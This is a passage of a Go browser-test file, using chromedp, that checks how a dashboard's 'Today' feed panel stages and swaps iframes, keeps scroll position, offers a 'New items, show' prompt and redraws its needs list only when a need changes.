	feed.record = `{"schema":"dhnt.today/v1","generated_at":"2026-12-24T12:00:00Z","last_seen":"2026-12-24T11:00:00Z","sections":[{"id":"work","title":"Work","items":[{"id":"t1","title":"Item 1"}]}]}`
	opts := Options{
		Panels: []Panel{
			{Name: "today", Label: "Today", Path: "/today/", Mode: atlas.WebProxy, Port: feed.port, Available: true},
		},
	}
	base, ctx, _ := domEnv(t, opts)
	if err := chromedp.Run(ctx, chromedp.Navigate(base+"/today/")); err != nil {
		t.Fatal(err)
	}
	if err := waitTodayFrameReady(ctx); err != nil {
		t.Fatalf("today frame not ready: %v", err)
	}
	// Since the stream story the visible frame is never rewritten in place:
	// new content is staged in a second frame and that frame takes over.
	// Count srcdoc writes on the visible frame (must stay zero) and remember
	// the node so a takeover is observable as a node change.
	if err := chromedp.Run(ctx, chromedp.Evaluate(`(() => {
		window.__srcdocWrites = 0;
		const f = document.querySelector('#today-feed-frame');
		window.__frame0 = f;
		const desc = Object.getOwnPropertyDescriptor(HTMLIFrameElement.prototype, 'srcdoc');
		Object.defineProperty(f, 'srcdoc', {
			configurable: true,
			get() { return desc.get.call(this); },
			set(v) { window.__srcdocWrites += 1; return desc.set.call(this, v); }
		});
	})()`, nil)); err != nil {
		t.Fatal(err)
	}
	// Update only generated_at and last_seen -> must NOT reload frame.
	feed.mu.Lock()
	feed.record = `{"schema":"dhnt.today/v1","generated_at":"2026-12-24T12:01:00Z","last_seen":"2026-12-24T11:01:00Z","sections":[{"id":"work","title":"Work","items":[{"id":"t1","title":"Item 1"}]}]}`
	feed.mu.Unlock()
	var writesAfterTimeOnly int
	if err := chromedp.Run(ctx,
		chromedp.Evaluate(`window.todayRefresh && window.todayRefresh()`, nil),
		chromedp.Sleep(250*time.Millisecond),
		chromedp.Evaluate(`window.__srcdocWrites`, &writesAfterTimeOnly),
	); err != nil {
		t.Fatal(err)
	}
	if writesAfterTimeOnly != 0 {
		t.Fatalf("frame reloaded %d time(s) on timestamp-only change (generated_at/last_seen)", writesAfterTimeOnly)
	}

	// Add a new item -> the staged frame must take over exactly once, with
	// no srcdoc rewrite of the frame that was visible.
	feed.mu.Lock()
	feed.record = `{"schema":"dhnt.today/v1","generated_at":"2026-12-24T12:02:00Z","last_seen":"2026-12-24T11:02:00Z","sections":[{"id":"work","title":"Work","items":[{"id":"t1","title":"Item 1"},{"id":"t2","title":"Item 2"}]}]}`
	feed.mu.Unlock()
	var writesAfterNewItem int
	var tookOver bool
	if err := chromedp.Run(ctx,
		chromedp.Evaluate(`window.todayRefresh && window.todayRefresh()`, nil),
		chromedp.Sleep(1100*time.Millisecond),
		chromedp.Evaluate(`window.__srcdocWrites`, &writesAfterNewItem),
		chromedp.Evaluate(`document.querySelector('#today-feed-frame') !== window.__frame0`, &tookOver),
	); err != nil {
		t.Fatal(err)
	}
	if writesAfterNewItem != 0 {
		t.Fatalf("visible frame was rewritten %d time(s) after new item, want staged takeover only", writesAfterNewItem)
	}
	if !tookOver {
		t.Fatal("staged frame did not take over after new item")
	}
}

// While the person has focus in the feed frame, a changed record must not
// swap the frame; the page offers "New items, show" and swaps on the click.
func TestTodayFocusedFrameOffersNewItems(t *testing.T) {
	feedHTML := `<!doctype html><html><head><meta charset="utf-8"><title>Focus</title></head><body>
<p>loaded</p>
<script>
window.parent.postMessage({ bridge: 'today', call: 'size', height: 222 }, '*');
</script></body></html>`
	feed := newFakeTodayFeed(t, feedHTML)
	feed.record = `{"schema":"dhnt.today/v1","generated_at":"2026-12-24T12:00:00Z","last_seen":"2026-12-24T11:00:00Z","sections":[{"id":"work","title":"Work","items":[{"id":"t1","title":"Item 1"}]}]}`
	opts := Options{
		Panels: []Panel{
			{Name: "today", Label: "Today", Path: "/today/", Mode: atlas.WebProxy, Port: feed.port, Available: true},
		},
	}
	base, ctx, _ := domEnv(t, opts)
	if err := chromedp.Run(ctx, chromedp.Navigate(base+"/today/")); err != nil {
		t.Fatal(err)
	}
	if err := waitTodayFrameReady(ctx); err != nil {
		t.Fatalf("today frame not ready: %v", err)
	}
	if err := chromedp.Run(ctx, chromedp.Evaluate(`(() => {
		window.__frame0 = document.querySelector('#today-feed-frame');
		window.__frame0.focus();
		return document.activeElement === window.__frame0;
	})()`, nil)); err != nil {
		t.Fatal(err)
	}
	feed.mu.Lock()
	feed.record = `{"schema":"dhnt.today/v1","generated_at":"2026-12-24T12:02:00Z","last_seen":"2026-12-24T11:02:00Z","sections":[{"id":"work","title":"Work","items":[{"id":"t1","title":"Item 1"},{"id":"t2","title":"Item 2"}]}]}`
	feed.mu.Unlock()
	var offered, sameFrame bool
	if err := chromedp.Run(ctx,
		chromedp.Evaluate(`window.todayRefresh && window.todayRefresh()`, nil),
		chromedp.Sleep(500*time.Millisecond),
		chromedp.Evaluate(`(() => { const b = document.querySelector('#today-feed-update'); return !!b && !b.hidden; })()`, &offered),
		chromedp.Evaluate(`document.querySelector('#today-feed-frame') === window.__frame0`, &sameFrame),
	); err != nil {
		t.Fatal(err)
	}
	if !offered {
		t.Fatal("focused frame was not offered 'New items, show'")
	}
	if !sameFrame {
		t.Fatal("frame swapped while it had focus")
	}
	var tookOver bool
	if err := chromedp.Run(ctx,
		chromedp.Evaluate(`document.querySelector('#today-feed-update').click()`, nil),
		chromedp.Sleep(1300*time.Millisecond),
		chromedp.Evaluate(`document.querySelector('#today-feed-frame') !== window.__frame0`, &tookOver),
	); err != nil {
		t.Fatal(err)
	}
	if !tookOver {
		t.Fatal("staged frame did not take over after 'New items, show' was clicked")
	}
}

// A staged page that never reports a size keeps the change pending: after
// the staging wait the page offers "New items, show" instead of dropping it.
func TestTodayStagingTimeoutOffersUpdate(t *testing.T) {
	feedHTML := `<!doctype html><html><head><meta charset="utf-8"><title>Slow</title></head><body><p>loaded</p><script>const t0=Date.now(); while(Date.now()-t0<3000){}</script></body></html>`
	feed := newFakeTodayFeed(t, feedHTML)
	feed.record = `{"schema":"dhnt.today/v1","generated_at":"2026-12-24T12:00:00Z","sections":[{"id":"work","title":"Work","items":[{"id":"t1","title":"Item 1"}]}]}`
	opts := Options{Panels: []Panel{{Name: "today", Label: "Today", Path: "/today/", Mode: atlas.WebProxy, Port: feed.port, Available: true}}}
	base, ctx, _ := domEnv(t, opts)
	if err := chromedp.Run(ctx, chromedp.Navigate(base+"/today/")); err != nil {
		t.Fatal(err)
	}
	if err := waitTodayFrameReady(ctx); err != nil {
		t.Fatalf("today frame not ready: %v", err)
	}
	feed.mu.Lock()
	feed.record = `{"schema":"dhnt.today/v1","generated_at":"2026-12-24T12:02:00Z","sections":[{"id":"work","title":"Work","items":[{"id":"t1","title":"Item 1"},{"id":"t2","title":"Item 2"}]}]}`
	feed.mu.Unlock()
	var offered bool
	if err := chromedp.Run(ctx,
		chromedp.Evaluate(`window.todayStagingTimeoutMs = 300; window.todayRefresh && window.todayRefresh()`, nil),
		chromedp.Sleep(7*time.Second),
		chromedp.Evaluate(`(() => { const b = document.querySelector('#today-feed-update'); return !!b && !b.hidden; })()`, &offered),
	); err != nil {
		t.Fatal(err)
	}
	if !offered {
		t.Fatal("timed-out staging dropped the change instead of offering it")
	}
}

// The needs list redraws only when a need changes, not when clocks or
// gauges inside the board payload move.
func TestTodayNeedsRedrawOnlyOnNeedChange(t *testing.T) {
	feed := newFakeTodayFeed(t, `<!doctype html><html><body><p>loaded</p><script>window.parent.postMessage({ bridge: 'today', call: 'size', height: 222 }, '*');</script></body></html>`)
	feed.record = `{"schema":"dhnt.today/v1","sections":[{"id":"work","title":"Work","items":[]}]}`
	opts := Options{Panels: []Panel{{Name: "today", Label: "Today", Path: "/today/", Mode: atlas.WebProxy, Port: feed.port, Available: true}}}
	base, ctx, _ := domEnv(t, opts)
	if err := chromedp.Run(ctx, chromedp.Navigate(base+"/today/")); err != nil {
		t.Fatal(err)
	}
	if err := waitTodayFrameReady(ctx); err != nil {
		t.Fatalf("today frame not ready: %v", err)
	}
	var count int
	if err := chromedp.Run(ctx, chromedp.Evaluate(`(() => {
		window.__needsCalls = 0;
		const orig = window.bashyBoard.renderNeeds.bind(window.bashyBoard);
		window.bashyBoard.renderNeeds = function (b, h, cb, o) { window.__needsCalls += 1; return orig(b, h, cb, o); };
		const realFetch = window.fetch.bind(window);
		window.fetch = function (input) {
			const url = typeof input === 'string' ? input : (input && input.url) || '';
			if (url.indexOf('api/sprint') >= 0) {
				return Promise.resolve({ ok: true, json: () => Promise.resolve(window.__board) });
			}
			return realFetch(input);
		};
		window.__board = { needs_you: [{ id: 'n1', short: 'n1', title: 'Decide', elapsed_seconds: 1 }], can_answer: true };
		window.todayLoadNeeds();
		return true;
	})()`, nil),
		chromedp.Sleep(400*time.Millisecond),
		chromedp.Evaluate(`window.__needsCalls`, &count),
	); err != nil {
		t.Fatal(err)
	}
	if count != 1 {
		t.Fatalf("first board caused %d needs redraws, want 1", count)
	}
	if err := chromedp.Run(ctx,
		chromedp.Evaluate(`(() => { window.__board = { needs_you: [{ id: 'n1', short: 'n1', title: 'Decide', elapsed_seconds: 99 }], can_answer: true, generated_at: 'later' }; window.todayLoadNeeds(); return true; })()`, nil),
		chromedp.Sleep(400*time.Millisecond),
		chromedp.Evaluate(`window.__needsCalls`, &count),
	); err != nil {
		t.Fatal(err)
	}
	if count != 1 {
		t.Fatalf("moving clock redrew the needs list (%d calls)", count)
	}
	if err := chromedp.Run(ctx,
		chromedp.Evaluate(`(() => { window.__board = { needs_you: [{ id: 'n1', short: 'n1', title: 'Decide', message: 'changed question' }], can_answer: true }; window.todayLoadNeeds(); return true; })()`, nil),
		chromedp.Sleep(400*time.Millisecond),
		chromedp.Evaluate(`window.__needsCalls`, &count),
	); err != nil {
		t.Fatal(err)
	}
	if count != 2 {
		t.Fatalf("a changed message caused %d needs redraws, want 2 total", count)
	}
	if err := chromedp.Run(ctx,
		chromedp.Evaluate(`(() => { window.__board = { needs_you: [{ id: 'n1', short: 'n1', title: 'Decide', message: 'changed question' }, { id: 'n2', short: 'n2', title: 'Decide more' }], can_answer: true }; window.todayLoadNeeds(); return true; })()`, nil),
		chromedp.Sleep(400*time.Millisecond),
		chromedp.Evaluate(`window.__needsCalls`, &count),
	); err != nil {
		t.Fatal(err)
	}
	if count != 3 {
		t.Fatalf("a new need caused %d needs redraws, want 3 total", count)
	}
}

// The plan's main case: ten count changes and one changed row on a scrolled
// page. The status line moves, the row takes over, scroll is kept, and the
// visible frame is never blank.
func TestTodayStreamMainScenario(t *testing.T) {
	oldTick, oldAge := todayStreamTick, todayRecordMaxAge
	todayStreamTick, todayRecordMaxAge = 50*time.Millisecond, 200*time.Millisecond
	t.Cleanup(func() { todayStreamTick, todayRecordMaxAge = oldTick, oldAge })
	feedHTML := `<!doctype html><html><body><div id="x">loading</div><script>
fetch('./data.json').then(r=>r.json()).then(d=>{ document.getElementById('x').innerHTML = d.sections[0].items.map(i=>'<p style="height:200px">'+i.title+'</p>').join(''); });
</script></body></html>`
	feed := newFakeTodayFeed(t, feedHTML)
	mk := func(stats, items string) string {
		return `{"schema":"dhnt.today/v1","stats":"` + stats + `","sections":[{"id":"work","title":"Work","items":[` + items + `]}]}`
	}
	items1 := `{"id":"a","title":"A"},{"id":"b","title":"B"},{"id":"c","title":"C"}`
	feed.record = mk("live 0", items1)
	opts := Options{Panels: []Panel{{Name: "today", Label: "Today", Path: "/today/", Mode: atlas.WebProxy, Port: feed.port, Available: true}}}
	base, ctx, _ := domEnv(t, opts)
	if err := chromedp.Run(ctx, chromedp.Navigate(base+"/today/"), chromedp.Sleep(2*time.Second),
		chromedp.Evaluate(`(() => { window.__f0 = document.querySelector('#today-feed-frame'); window.scrollTo(0, 120); window.__y = window.scrollY; return window.__y; })()`, nil),
	); err != nil {
		t.Fatal(err)
	}
	for i := 1; i <= 10; i++ {
		want := "live " + string(rune('0'+i))
		feed.mu.Lock()
		feed.record = mk(want, items1)
		feed.mu.Unlock()
		var blank bool
		if err := chromedp.Run(ctx,
			chromedp.Poll(`[...document.querySelector('#today-status').children].some(t=>t.textContent === '`+want+`')`, nil, chromedp.WithPollingInterval(50*time.Millisecond), chromedp.WithPollingTimeout(5*time.Second)),
			chromedp.Evaluate(`document.querySelector('#today-feed-frame').offsetHeight === 0`, &blank),
		); err != nil {
			t.Fatalf("status did not reach %q over the stream: %v", want, err)
		}
		if blank {
			t.Fatalf("frame went blank on count change %d", i)
		}
	}
	feed.mu.Lock()
	feed.record = mk("live final", items1+`,{"id":"d","title":"D"}`)
	feed.mu.Unlock()
	var took bool
	var y float64
	if err := chromedp.Run(ctx,
		chromedp.Poll(`[...document.querySelector('#today-status').children].some(t=>t.textContent === 'live final')`, nil, chromedp.WithPollingInterval(50*time.Millisecond), chromedp.WithPollingTimeout(5*time.Second)),
		chromedp.Poll(`document.querySelector('#today-feed-frame') !== window.__f0`, nil, chromedp.WithPollingInterval(50*time.Millisecond), chromedp.WithPollingTimeout(5*time.Second)),
		chromedp.Evaluate(`document.querySelector('#today-feed-frame') !== window.__f0`, &took),
		chromedp.Evaluate(`window.scrollY`, &y),
	); err != nil {
		t.Fatal(err)
	}
	if !took {
		t.Fatal("changed row never took over")
	}
	var y0 float64
	if err := chromedp.Run(ctx, chromedp.Evaluate(`window.__y`, &y0)); err != nil {
		t.Fatal(err)
	}
	if y != y0 {
		t.Fatalf("scroll moved at takeover: %v -> %v", y0, y)
	}
}

// Shaped like the shipped page: data and view are read together and the
// page draws only when both are back, with the view the slow one.
func TestTodayShippedShapeSlowView(t *testing.T) {
	oldTick, oldAge := todayStreamTick, todayRecordMaxAge
	todayStreamTick, todayRecordMaxAge = 50*time.Millisecond, 200*time.Millisecond
	t.Cleanup(func() { todayStreamTick, todayRecordMaxAge = oldTick, oldAge })
	feed := newFakeTodayFeed(t, `<!doctype html><html><body><div id="x">loading</div><script>
Promise.all([fetch('./data.json').then(r=>r.json()), fetch('./view.json').then(r=>r.json())]).then(([d])=>{ document.getElementById('x').innerHTML = d.sections[0].items.map(i=>'<p style="height:300px">'+i.title+'</p>').join(''); });
</script></body></html>`)
	feed.viewDelay = 600 * time.Millisecond
	mk := func(items string) string {
		return `{"schema":"dhnt.today/v1","stats":"1","sections":[{"id":"work","title":"Work","items":[` + items + `]}]}`
	}
	six := `{"id":"a","title":"A"},{"id":"b","title":"B"},{"id":"c","title":"C"},{"id":"d","title":"D"},{"id":"e","title":"E"},{"id":"f","title":"F"}`
	feed.record = mk(six)
	base, ctx, _ := domEnv(t, Options{Panels: []Panel{{Name: "today", Label: "Today", Path: "/today/", Mode: atlas.WebProxy, Port: feed.port, Available: true}}})
	var h0, minH, y0, minY float64
	if err := chromedp.Run(ctx, chromedp.Navigate(base+"/today/"), chromedp.Sleep(2500*time.Millisecond),
		chromedp.Evaluate(`window.scrollTo(0,1200); window.__f0=document.querySelector('#today-feed-frame'); window.__minH=1e9; window.__minY=1e9;
(function tick(){const f=document.querySelector('#today-feed-frame'); window.__minH=Math.min(window.__minH,f?f.offsetHeight:0); window.__minY=Math.min(window.__minY,window.scrollY); requestAnimationFrame(tick)})(); window.__f0.offsetHeight`, &h0),
		chromedp.Evaluate(`window.scrollY`, &y0)); err != nil {
		t.Fatal(err)
	}
	feed.mu.Lock()
	feed.record = mk(six + `,{"id":"g","title":"G"}`)
	feed.mu.Unlock()
	var took bool
	if err := chromedp.Run(ctx, chromedp.Sleep(3*time.Second),
		chromedp.Evaluate(`document.querySelector('#today-feed-frame')!==window.__f0`, &took),
		chromedp.Evaluate(`window.__minH`, &minH), chromedp.Evaluate(`window.__minY`, &minY)); err != nil {
		t.Fatal(err)
	}
	if !took || minH < h0 || minY < y0 {
		t.Fatalf("shipped-shaped page jumped: before=%v lowest=%v scroll %v->%v tookOver=%v", h0, minH, y0, minY, took)
	}
}

// Review #10: run the page with the REAL shipped examples/today/cmd/server/index.html
// and view.json, capture normal-state desktop and narrow screenshots (one open need,
// some work, NO amber fallback notice).
func TestTodayRealShippedFeed(t *testing.T) {
	indexPath := filepath.Join("..", "..", "..", "bashy", "bundled", "today", "cmd", "server", "index.html")
	viewPath := filepath.Join("..", "..", "..", "bashy", "bundled", "today", "cmd", "server", "view.json")
	rawHTML, err := os.ReadFile(indexPath)
	if err != nil {
		t.Skipf("sibling bashy checkout not present: %v", err)
	}
	rawView, err := os.ReadFile(viewPath)
	if err != nil {
		t.Fatal(err)
	}
	realHTML := strings.ReplaceAll(string(rawHTML), "{{.}}", "")
	feed := newFakeTodayFeed(t, realHTML)
	feed.view = string(rawView)
	feed.record = `{
		"schema": "dhnt.today/v1",
		"owner": "owner",
		"stats": "2 agents live · 1 sprint running",
		"sections": [
			{
				"id": "needs_you",
				"title": "Needs you",
				"items": [
					{
						"id": "approve:1",
						"title": "Approve release",
						"summary": "Waiting for your go-ahead",
						"answers": [{"label": "Allow", "command": "bashy approve allow 1"}]
					}
				]
			},
			{
				"id": "work",
				"title": "Work",
				"items": [
					{"id": "todo:1", "title": "Update team notes", "summary": "Draft ready for review", "next": "Review the draft when ready"},
					{"id": "todo:2", "title": "Check weekly summary", "summary": "3 items finished today", "next": "Open Sprints to see progress"}
				]
			}
		],
		"caught_up": "You are caught up.",
		"links": [{"label": "All apps", "url": "https://dhnt.io/periscope/"}]
	}`
	wrap := func(next http.Handler) http.Handler {
		return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			if r.URL.Path == "/api/sprint" && r.Method == http.MethodGet {
				w.Header().Set("Content-Type", "application/json")
				_, _ = w.Write([]byte(`{
					"can_answer": true,
					"needs_you": [{
						"id": "need-1",
						"short": "need-1",
						"kind": "Approval",
						"state": "waiting",
						"urgency": "normal",
						"description": "Allow test deploy",
						"recommend": "allow",
						"options": [
							{"id": "allow", "name": "Allow this deploy"},
							{"id": "deny", "name": "Deny"}
						]
					}]
				}`))
				return
			}
			next.ServeHTTP(w, r)
		})
	}
	opts := Options{
		Panels: []Panel{
			{Name: "today", Label: "Today", Path: "/today/", Mode: atlas.WebProxy, Port: feed.port, Available: true},
			{Name: "sprint", Label: "Sprint", Path: "/sprint/", Available: true, Views: []string{atlas.WebViewBeside}},
		},
	}
	base, ctx, _ := domEnvWrapped(t, opts, wrap)
	if err := chromedp.Run(ctx, chromedp.Navigate(base+"/today/")); err != nil {
		t.Fatal(err)
	}
	if err := waitTodayFrameReady(ctx); err != nil {
		t.Fatalf("real shipped today frame not ready: %v", err)
	}
	var noticeHidden bool
	var needsText string
	var hasDeclineAll, hasThisOutpost bool
	if err := chromedp.Run(ctx,
		chromedp.WaitVisible(`#today-needs .bd-need`, chromedp.ByQuery),
		chromedp.Sleep(500*time.Millisecond),
		chromedp.Evaluate(`document.querySelector('#today-feed-notice')?.hidden === true`, &noticeHidden),
		chromedp.Text(`#today-needs`, &needsText, chromedp.ByQuery),
		chromedp.Evaluate(`document.querySelector('#today-needs')?.innerText.includes('Decline all')`, &hasDeclineAll),
		chromedp.Evaluate(`document.querySelector('#today-needs')?.innerText.includes('This outpost')`, &hasThisOutpost),
	); err != nil {
		t.Fatal(err)
	}
	if !noticeHidden {
		t.Fatalf("normal real shipped feed must show NO fallback notice")
	}
	if hasDeclineAll {
		t.Fatalf("Needs you must not show 'Decline all' when Deny is among the choices; got %q", needsText)
	}
	if hasThisOutpost {
		t.Fatalf("Needs you on Today must not show 'This outpost' jargon; got %q", needsText)
	}

	if dir := os.Getenv("TODAY_SCREENSHOT_DIR"); dir != "" {
		var bufDesktop, bufNarrow []byte
		if err := chromedp.Run(ctx,
			chromedp.EmulateViewport(1280, 800),
			chromedp.Sleep(250*time.Millisecond),
			chromedp.FullScreenshot(&bufDesktop, 90),
			chromedp.EmulateViewport(390, 844),
			chromedp.Sleep(250*time.Millisecond),
			chromedp.FullScreenshot(&bufNarrow, 90),
		); err != nil {
			t.Fatalf("screenshot: %v", err)
		}
		if err := os.WriteFile(filepath.Join(dir, "today-desktop.png"), bufDesktop, 0o644); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(dir, "today-narrow.png"), bufNarrow, 0o644); err != nil {
			t.Fatal(err)
		}
	}
}
